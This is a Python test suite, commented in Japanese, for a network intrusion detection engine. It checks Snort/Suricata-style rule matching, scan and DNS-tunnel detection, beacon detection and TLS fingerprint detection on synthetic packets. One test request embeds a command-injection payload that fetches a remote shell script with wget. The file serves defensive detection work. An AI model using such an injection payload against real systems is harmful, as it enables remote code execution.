#!/usr/bin/env python3
"""
内蔵検知エンジンのテスト（外部エンジン不要。dpkt でテスト用の通信を作って確かめる）。

  1. ルール照合（snort_rule_engine）: offset/depth・distance/within・否定・pcre・
     ポート・向き・HTTP/DNS のバッファが Snort / Suricata の意味どおりに効くか。
     以前の「content をつないだ正規表現」では誤検知していた例も入れている
  2. 振る舞い検知: FIN/NULL/Xmas スキャン・UDP スキャン・ping/ARP スイープ・
     少数でもランダムな DNS トンネル・jitter 付きビーコン・UDP のビーコン
  3. 暗号化通信の外側: SNI なしの外部 TLS・IP の SNI・既知の悪性 JA3・
     OAST / トンネルサービスの名前
  それぞれ「当たってはいけない通信」も入れて、誤検知しないことも確かめる。

実行:  python3 test_detection_engine.py
"""
import io
import json
import random
import socket
import struct
import sys
import tempfile
from pathlib import Path

import dpkt

import ips_rule_import
import pcap_analyzer
import snort_rule_engine as eng

FAILS = []
OK = 0


def check(name, cond, detail=""):
    global OK
    if cond:
        OK += 1
        print(f"  [OK] {name}")
    else:
        FAILS.append(name)
        print(f"  [NG] {name} {detail}")


# ───────────────────────── パケットを作る道具 ─────────────────────────

def _ip(a):
    return socket.inet_aton(a)


def _eth(ip_pkt):
    return dpkt.ethernet.Ethernet(src=b"\x00\x11\x22\x33\x44\x55", dst=b"\x66\x77\x88\x99\xaa\xbb",
                                  type=dpkt.ethernet.ETH_TYPE_IP, data=ip_pkt)


def tcp(src, dst, sp, dp, flags, data=b"", seq=1000):
    t = dpkt.tcp.TCP(sport=sp, dport=dp, flags=flags, seq=seq, data=data)
    return _eth(dpkt.ip.IP(src=_ip(src), dst=_ip(dst), p=6, data=t, ttl=64))


def udp(src, dst, sp, dp, data=b""):
    u = dpkt.udp.UDP(sport=sp, dport=dp, data=data)
    u.ulen = len(u)
    return _eth(dpkt.ip.IP(src=_ip(src), dst=_ip(dst), p=17, data=u, ttl=64))


def icmp(src, dst, typ, code, data):
    i = dpkt.icmp.ICMP(type=typ, code=code, data=data)
    return _eth(dpkt.ip.IP(src=_ip(src), dst=_ip(dst), p=1, data=i, ttl=64))


def echo(src, dst):
    return icmp(src, dst, 8, 0, dpkt.icmp.ICMP.Echo(id=1, seq=1, data=b"abcdefgh"))


def port_unreach(router, orig_src, orig_dst, dport):
    inner = dpkt.ip.IP(src=_ip(orig_src), dst=_ip(orig_dst), p=17,
                       data=dpkt.udp.UDP(sport=40000, dport=dport, data=b""))
    return icmp(router, orig_src, 3, 3, b"\x00\x00\x00\x00" + bytes(inner)[:28])


def arp_req(sender, target):
    a = dpkt.arp.ARP(op=1, sha=b"\x00\x11\x22\x33\x44\x55", spa=_ip(sender),
                     tha=b"\x00" * 6, tpa=_ip(target))
    return dpkt.ethernet.Ethernet(src=b"\x00\x11\x22\x33\x44\x55", dst=b"\xff" * 6,
                                  type=dpkt.ethernet.ETH_TYPE_ARP, data=a)


def dns_query(name, txid=1):
    q = struct.pack(">HHHHHH", txid, 0x0100, 1, 0, 0, 0)
    for lab in name.split("."):
        q += bytes([len(lab)]) + lab.encode()
    return q + b"\x00" + struct.pack(">HH", 1, 1)


def client_hello(sni=None, ciphers=(0x1301, 0x1302, 0xC02F, 0x002F), truncate=False):
    exts = b""
    if sni is not None:
        nm = sni.encode()
        body = struct.pack(">H", len(nm) + 3) + b"\x00" + struct.pack(">H", len(nm)) + nm
        exts += struct.pack(">HH", 0, len(body)) + body
    exts += struct.pack(">HH", 10, 4) + struct.pack(">HH", 2, 0x001D)          # supported_groups
    exts += struct.pack(">HH", 11, 2) + b"\x01\x00"                            # ec_point_formats
    cs = b"".join(struct.pack(">H", c) for c in ciphers)
    hello = (b"\x03\x03" + b"\x11" * 32 + b"\x00" + struct.pack(">H", len(cs)) + cs + b"\x01\x00"
             + struct.pack(">H", len(exts)) + exts)
    hs = b"\x01" + len(hello).to_bytes(3, "big") + hello
    rec = b"\x16\x03\x01" + struct.pack(">H", len(hs)) + hs
    return rec[:40] if truncate else rec


def write_pcap(pkts):
    """pkts: [(ts, frame)] → pcap バイト列"""
    buf = io.BytesIO()
    w = dpkt.pcap.Writer(buf)
    for ts, f in sorted(pkts, key=lambda x: x[0]):
        w.writepkt(bytes(f), ts=ts)
    return buf.getvalue()


T0 = 1_765_000_000.0


# ───────────────────────── 1. ルール照合 ─────────────────────────

def test_rule_engine():
    print("■ 1. ルール照合（Snort / Suricata の条件）")
    req = (b"GET /cgi-bin/login.cgi?user=admin&cmd=;wget%20http://x/a.sh HTTP/1.1\r\n"
           b"Host: 192.0.2.10\r\nUser-Agent: Mozilla/5.0\r\n\r\n")
    to80 = {"proto": "TCP", "src": "203.0.113.9", "dst": "10.0.0.10", "sp": 51515, "dp": 80, "to_server": True}

    # (説明, ルール, ペイロード, ctx, 当たるべきか)
    cases = [
        ("http.uri の content と distance/within",
         'alert http any any -> $HOME_NET any (msg:"a"; flow:to_server; http.uri; content:"login.cgi"; '
         'content:"cmd="; distance:0; content:"wget"; distance:0; within:10; sid:1;)', req, to80, True),
        ("within の外なら当たらない",
         'alert http any any -> $HOME_NET any (msg:"a"; http.uri; content:"login.cgi"; '
         'content:"wget"; distance:0; within:5; sid:2;)', req, to80, False),
        ("depth: 先頭 3 バイトの GET には当たる",
         'alert tcp any any -> any 80 (msg:"a"; content:"GET"; depth:3; sid:3;)', req, to80, True),
        ("offset: 4 バイト目以降の GET は無いので当たらない",
         'alert tcp any any -> any 80 (msg:"a"; content:"GET"; offset:4; sid:4;)', req, to80, False),
        ("否定 content: Host が一致するので当たらない",
         'alert tcp any any -> any 80 (msg:"a"; content:"login.cgi"; content:!"Host: 192.0.2.10"; sid:5;)',
         req, to80, False),
        ("宛先ポートが違えば当たらない（旧方式では当たっていた）",
         'alert tcp any any -> any 8080 (msg:"a"; content:"login.cgi"; sid:6;)', req, to80, False),
        ("$HTTP_PORTS の変数",
         'alert tcp any any -> any $HTTP_PORTS (msg:"a"; content:"login.cgi"; sid:7;)', req, to80, True),
        ("flow:to_client は要求の向きには当たらない（旧方式では当たっていた）",
         'alert tcp any any -> any any (msg:"a"; flow:established,to_client; content:"login.cgi"; sid:8;)',
         req, to80, False),
        ("Snort 2 の書き方（content の後ろの http_uri）",
         'alert tcp any any -> any 80 (msg:"a"; content:"wget"; http_uri; content:"Mozilla"; http_header; sid:9;)',
         req, to80, True),
        ("http_header の修飾子: User-Agent は URI に無いので当たらない",
         'alert tcp any any -> any 80 (msg:"a"; content:"Mozilla"; http_uri; sid:10;)', req, to80, False),
        ("pcre の R（直前の一致の直後から）",
         'alert tcp any any -> any 80 (msg:"a"; content:"user="; pcre:"/^admin&/R"; sid:11;)', req, to80, True),
        ("pcre の R が合わなければ当たらない",
         'alert tcp any any -> any 80 (msg:"a"; content:"user="; pcre:"/^root/R"; sid:12;)', req, to80, False),
        ("送信元 IP が $HOME_NET でなければ当たらない",
         'alert tcp $HOME_NET any -> any 80 (msg:"a"; content:"login.cgi"; sid:13;)', req, to80, False),
        ("dns.query（名前は . 区切りで照合）",
         'alert dns $HOME_NET any -> any any (msg:"a"; dns.query; content:"bad-c2.example"; nocase; endswith; sid:14;)',
         dns_query("api.BAD-C2.example"),
         {"proto": "UDP", "src": "10.0.0.5", "dst": "8.8.8.8", "sp": 50000, "dp": 53, "to_server": True}, True),
        ("tls.sni",
         'alert tls any any -> any any (msg:"a"; tls.sni; content:"evil.example"; endswith; sid:15;)',
         client_hello("www.evil.example"),
         {"proto": "TCP", "src": "10.0.0.5", "dst": "203.0.113.7", "sp": 50000, "dp": 443, "to_server": True}, True),
    ]
    for desc, rule, payload, ctx, want in cases:
        got = eng.match_rule(eng.compile_rule(rule), payload, ctx) is not None
        check(desc, got == want, f"(期待 {want} / 結果 {got})")

    r = eng.compile_rule('alert tcp any any -> any 80 (msg:"a"; content:"GET"; byte_test:2,>,10,0; sid:20;)')
    check("読めない条件は partial として記録", r["partial"] and "byte_test" in r["unsupported"])
    check("flowbits:noalert のルールは取り込まない",
          ips_rule_import.parse_rule('alert tcp any any -> any any (msg:"a"; flowbits:set,x; '
                                     'flowbits:noalert; content:"GET"; sid:21;)') is None)
    sigs = ips_rule_import.import_rules_text(
        'alert tcp any any -> any 80 (msg:"multi"; \\\n content:"GET"; depth:3; sid:22;)\n')
    check("行末 \\ で続くルールを 1 本として取り込む", len(sigs) == 1 and sigs[0].get("rule"))

    # pcap 全体を通した確認: ポート 80 の要求には当たり、8080 と応答の向きには当たらない
    rules = ('alert tcp any any -> any 80 (msg:"TEST login.cgi command injection"; flow:to_server; '
             'content:"login.cgi"; content:"cmd="; distance:0; classtype:web-application-attack; sid:9000001;)\n')
    sigs = ips_rule_import.import_rules_text(rules)
    with tempfile.TemporaryDirectory() as d:
        pth = Path(d) / "imp.json"
        ips_rule_import.save_imported(sigs, pth)
        loaded = pcap_analyzer._load_signatures_from(pth)
    saved = pcap_analyzer._IPS_SIGNATURES
    pcap_analyzer._IPS_SIGNATURES = saved + loaded
    try:
        resp = b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<a href='/cgi-bin/login.cgi?cmd=x'>"
        pk = [
            (T0, tcp("203.0.113.9", "10.0.0.10", 51515, 80, dpkt.tcp.TH_SYN)),
            (T0 + 0.1, tcp("203.0.113.9", "10.0.0.10", 51515, 80, dpkt.tcp.TH_ACK | dpkt.tcp.TH_PUSH, req)),
            (T0 + 0.2, tcp("10.0.0.10", "203.0.113.9", 80, 51515, dpkt.tcp.TH_ACK | dpkt.tcp.TH_PUSH, resp)),
            (T0 + 1.0, tcp("203.0.113.9", "10.0.0.11", 51516, 8080, dpkt.tcp.TH_SYN)),
            (T0 + 1.1, tcp("203.0.113.9", "10.0.0.11", 51516, 8080, dpkt.tcp.TH_ACK | dpkt.tcp.TH_PUSH, req)),
        ]
        res = pcap_analyzer.analyze_pcap(write_pcap(pk))
        hits = [a for a in res["ips_alerts"] if a["sig_id"] == "IMPORT-SID-9000001"]
        check("pcap: ポート 80 の要求にだけ当たる（8080 と応答には当たらない）",
              len(hits) == 1 and hits[0]["dst"] == "10.0.0.10" and hits[0]["dst_port"] == 80
              and hits[0]["engine"] == "rule", str(hits))
    finally:
        pcap_analyzer._IPS_SIGNATURES = saved


# ───────────────────────── 2. 振る舞い検知 ─────────────────────────

def test_behaviour():
    print("■ 2. 振る舞い検知")
    rnd = random.Random(7)
    pk = []
    t = T0
    # FIN スキャン 20 ポート / NULL スキャン 6 ポート
    for i, p in enumerate(range(20, 40)):
        pk.append((t + i * 0.01, tcp("10.0.0.66", "10.0.0.10", 40000, p, dpkt.tcp.TH_FIN)))
    for i, p in enumerate(range(100, 106)):
        pk.append((t + 1 + i * 0.01, tcp("10.0.0.67", "10.0.0.10", 40001, p, 0)))
    # UDP スキャン 30 ポート（うち 12 ポートは到達不能が返る）
    for i, p in enumerate(range(1000, 1030)):
        pk.append((t + 2 + i * 0.01, udp("10.0.0.66", "10.0.0.11", 40000, p, b"x")))
        if i < 12:
            pk.append((t + 2 + i * 0.01 + 0.001, port_unreach("10.0.0.11", "10.0.0.66", "10.0.0.11", p)))
    # 誤検知させない: DNS 応答が 40 個の別ポートへ返る / traceroute
    for i in range(40):
        pk.append((t + 3 + i * 0.01, udp("10.0.0.5", "10.0.0.53", 30000 + i, 53, dns_query(f"www{i}.example.com", i))))
        pk.append((t + 3 + i * 0.01 + 0.001, udp("10.0.0.53", "10.0.0.5", 53, 30000 + i, b"\x00" * 20)))
    for i in range(30):
        pk.append((t + 4 + i * 0.01, udp("10.0.0.7", "198.51.100.1", 40100, 33434 + i, b"t")))
    # ping スイープ 15 台 / ARP スイープ 40 個
    for i in range(15):
        pk.append((t + 5 + i * 0.01, echo("10.0.0.66", f"10.0.1.{i + 1}")))
    for i in range(40):
        pk.append((t + 6 + i * 0.01, arp_req("10.0.0.66", f"10.0.2.{i + 1}")))

    # DNS トンネル（12 件だけ、毎回ちがうランダムな長い名前）/ 普通の名前 12 件
    for i in range(12):
        sub = "".join(rnd.choice("abcdefghijklmnopqrstuvwxyz234567") for _ in range(32))
        pk.append((t + 7 + i * 0.5, udp("10.0.0.30", "10.0.0.53", 31000 + i, 53, dns_query(f"{sub}.tun-c2.net", 100 + i))))
        pk.append((t + 7 + i * 0.5 + 0.2, udp("10.0.0.30", "10.0.0.53", 32000 + i, 53,
                                              dns_query(f"img{i % 3}.cdn-normal.com", 200 + i))))

    # jitter 付きビーコン: ほぼ 60 秒ごと、ただし 2 回は抜け（間隔が大きく乱れる）
    bt = t + 10
    gaps = [60, 55, 64, 200, 58, 62, 57, 190, 61, 59, 63]
    pk.append((bt, tcp("10.0.0.20", "203.0.113.50", 50000, 8443, dpkt.tcp.TH_SYN)))
    for i, g in enumerate(gaps):
        bt += g
        pk.append((bt, tcp("10.0.0.20", "203.0.113.50", 50001 + i, 8443, dpkt.tcp.TH_SYN)))
    # 規則正しくない接続（誤検知させない）
    nt = t + 10
    for i in range(12):
        nt += rnd.choice([3, 40, 7, 120, 15, 300, 1, 90])
        pk.append((nt, tcp("10.0.0.21", "203.0.113.51", 52000 + i, 443, dpkt.tcp.TH_SYN)))
    # UDP のビーコン（30 秒ごと）と、NTP の 30 秒ごと（除外されるべき）
    for i in range(9):
        pk.append((t + 10 + i * 30, udp("10.0.0.22", "198.51.100.77", 45000, 9999, b"\x01\x02ping")))
        pk.append((t + 10 + i * 30, udp("10.0.0.23", "198.51.100.123", 45001, 123, b"\x1b" + b"\x00" * 47)))

    res = pcap_analyzer.analyze_pcap(write_pcap(pk))
    sp = res["scan_patterns"]

    def _has(typ, **kw):
        return [x for x in sp if x["type"] == typ and all(x.get(k) == v for k, v in kw.items())]

    check("FIN スキャンを検知", _has("stealth_scan", src="10.0.0.66", scan_kind="FIN"))
    check("NULL スキャンを検知", _has("stealth_scan", src="10.0.0.67", scan_kind="NULL"))
    u = _has("udp_scan", src="10.0.0.66", dst="10.0.0.11")
    check("UDP スキャンを検知（到達不能 12 ポート）", u and u[0]["unreachable_ports"] == 12, str(u))
    check("DNS 応答が多数のポートへ返っても UDP スキャンにしない",
          not _has("udp_scan", src="10.0.0.53"))
    check("traceroute を UDP スキャンにしない", not _has("udp_scan", src="10.0.0.7"))
    check("ping スイープを検知", _has("ping_sweep", src="10.0.0.66", host_count=15))
    check("ARP スイープを検知", _has("arp_sweep", src="10.0.0.66", host_count=40))

    dt = {d["domain"]: d for d in res["dns_tunneling"]}
    check("少数（12 件）でもランダムな名前の DNS トンネルを検知", "tun-c2.net" in dt, str(list(dt)))
    check("普通の名前は DNS トンネルにしない", "cdn-normal.com" not in dt)

    bc = {(b["src"], b["dst"], b["dst_port"]): b for b in res["beaconing"]}
    b1 = bc.get(("10.0.0.20", "203.0.113.50", 8443))
    check("jitter・抜けのあるビーコンを検知", b1 is not None and b1["jitter"] and 55 <= b1["interval_sec"] <= 65,
          str(b1))
    check("不規則な接続はビーコンにしない", ("10.0.0.21", "203.0.113.51", 443) not in bc)
    b2 = bc.get(("10.0.0.22", "198.51.100.77", 9999))
    check("UDP のビーコンを検知", b2 is not None and b2["protocol"] == "UDP", str(b2))
    check("NTP の定期通信はビーコンにしない", ("10.0.0.23", "198.51.100.123", 123) not in bc)
    risk = {h["host"]: h for h in res["host_risk"]}
    check("スキャンがホスト別リスクに入る", "10.0.0.66" in risk and
          any("ステルススキャン" in f for f in risk["10.0.0.66"].get("factors", [])), str(risk.get("10.0.0.66")))


# ───────────────────────── 3. 暗号化通信の外側 ─────────────────────────

def test_tls_outside():
    print("■ 3. 暗号化通信の外側（SNI・JA3）")
    pk = []
    t = T0

    def _conn(i, client, server, ch, port=443):
        sp = 50100 + i
        pk.append((t + i, tcp(client, server, sp, port, dpkt.tcp.TH_SYN)))
        pk.append((t + i + 0.1, tcp(client, server, sp, port, dpkt.tcp.TH_ACK | dpkt.tcp.TH_PUSH, ch)))

    _conn(0, "10.0.0.40", "203.0.113.60", client_hello(None))                     # SNI なし・外部
    _conn(1, "10.0.0.41", "198.51.100.5", client_hello("198.51.100.5"))           # SNI が IP
    _conn(2, "10.0.0.42", "203.0.113.61", client_hello("x9.oast.fun"))            # OAST
    _conn(3, "10.0.0.43", "203.0.113.62", client_hello("abc.trycloudflare.com"))  # トンネル
    _conn(4, "10.0.0.44", "203.0.113.63", client_hello("www.example.com"))        # 普通
    _conn(5, "10.0.0.45", "203.0.113.64", client_hello(None, truncate=True))      # 分割された ClientHello
    _conn(6, "10.0.0.46", "10.0.0.200", client_hello(None))                       # 内部宛ての SNI なし
    bad_ch = client_hello("cdn.example.net", ciphers=(0x0035, 0x000A))
    _conn(7, "10.0.0.47", "203.0.113.65", bad_ch)                                 # 悪性 JA3（テスト用に登録）

    bad_ja3 = pcap_analyzer._compute_ja3(bad_ch)["ja3"]
    pcap_analyzer._TLS_INDICATORS["ja3"][bad_ja3] = "テスト用の悪性指紋"
    try:
        res = pcap_analyzer.analyze_pcap(write_pcap(pk))
    finally:
        pcap_analyzer._TLS_INDICATORS["ja3"].pop(bad_ja3, None)

    an = {(a["type"], a["client"]) for a in res["tls_anomalies"]}
    check("SNI なしの外部 TLS を検知", ("no_sni", "10.0.0.40") in an, str(an))
    check("SNI が IP アドレスの TLS を検知", ("ip_sni", "10.0.0.41") in an)
    check("既知の悪性 JA3 を検知", ("known_bad_ja3", "10.0.0.47") in an)
    check("普通の TLS は何も出さない", not any(c == "10.0.0.44" for _, c in an))
    check("分割された ClientHello は SNI なしにしない", not any(c == "10.0.0.45" for _, c in an))
    check("内部宛ての SNI なしは出さない", not any(c == "10.0.0.46" for _, c in an))
    sd = {d["domain"]: d for d in res["suspicious_destinations"]}
    check("OAST の名前を検知（重大度 high）", sd.get("x9.oast.fun", {}).get("severity") == "high", str(sd))
    check("トンネルサービスの名前を検知", sd.get("abc.trycloudflare.com", {}).get("group") == "tunnel")
    check("普通の名前は怪しい外部アクセスにしない", "www.example.com" not in sd)
    risk = {h["host"]: h for h in res["host_risk"]}
    check("悪性 JA3 がホスト別リスクに入る", "10.0.0.47" in risk)

    # threat_intel: SSLBL 形式の JA3 一覧を読めるか
    import threat_intel
    with tempfile.TemporaryDirectory() as d:
        (Path(d) / "downloaded_sslbl_ja3.txt").write_text(
            "# test\n" + bad_ja3 + ",2019-01-01 00:00:00,2019-02-01 00:00:00,TestFamily\n", encoding="utf-8")
        ind = threat_intel.load_indicators(Path(d))
    check("threat_intel が SSLBL 形式の JA3 一覧を読める", ind["ja3"].get(bad_ja3) == "TestFamily")


def main() -> int:
    json.loads((Path(__file__).parent / "tls_indicators.json").read_text(encoding="utf-8"))
    test_rule_engine()
    test_behaviour()
    test_tls_outside()
    print(f"{OK}/{OK + len(FAILS)} 件 OK")
    for f in FAILS:
        print("[FAIL]", f)
    return 1 if FAILS else 0


if __name__ == "__main__":
    sys.exit(main())
